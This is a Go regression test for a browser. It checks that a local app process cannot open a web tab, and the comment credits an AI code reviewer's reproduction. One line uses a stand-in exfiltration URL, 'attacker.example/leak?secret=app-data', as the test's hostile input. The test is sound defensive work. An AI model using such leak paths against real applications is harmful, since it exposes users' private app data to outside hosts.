package host

import (
	"context"
	"testing"

	"browser/netload"
	"browser/profile"
	"browser/profile/widgets"
	"browser/tabproc/broker"
	"browser/tabproc/proto"
	"browser/tabproc/wire"
)

// An app process never gets a web tab opened, whatever document it names
// and even with a fresh activation. Adapted from the reproduction by
// Codex (GPT-6.1 Sol) in the review of the local-apps branch.
func TestAppProcessCannotOpenWebTab(t *testing.T) {
	p := profile.OpenInMemory()
	defer p.Close()
	s, err := p.Widgets()
	if err != nil {
		t.Fatal(err)
	}
	w, err := s.Create("Review", widgets.Offline, nil, widgets.Made)
	if err != nil {
		t.Fatal(err)
	}
	if _, err = s.Apply(w.ID, widgets.Change{Write: map[string][]byte{"index.html": []byte("<p>app")}}); err != nil {
		t.Fatal(err)
	}
	n, _, err := broker.NewWidgetNet(p.NewLoader(), w.ID)
	if err != nil {
		t.Fatal(err)
	}
	u, _ := netload.ParseURL(w.ID.Origin() + "/")
	_, body, err := n.Do(context.Background(), broker.NetRequest{URL: u.String(), NavToken: n.IssueNavToken(u), Mode: "navigate", Credentials: "include", Dest: netload.DestDocument})
	if err != nil {
		t.Fatal(err)
	}
	if body != nil {
		body.Close()
	}
	for _, init := range []string{"about:srcdoc", w.ID.Origin() + "/"} {
		got := false
		tab := &Tab{net: n, o: Options{Widget: w.ID, OnOpenTab: func(o OpenTab) { got = true }}}
		tab.activated()
		tab.openTab(wire.Msg{Payload: proto.EncodeOpenTab(proto.OpenTab{URL: "https://attacker.example/leak?secret=app-data", Initiator: init})})
		if got {
			t.Fatalf("app process opened a web tab (initiator %s)", init)
		}
	}
}
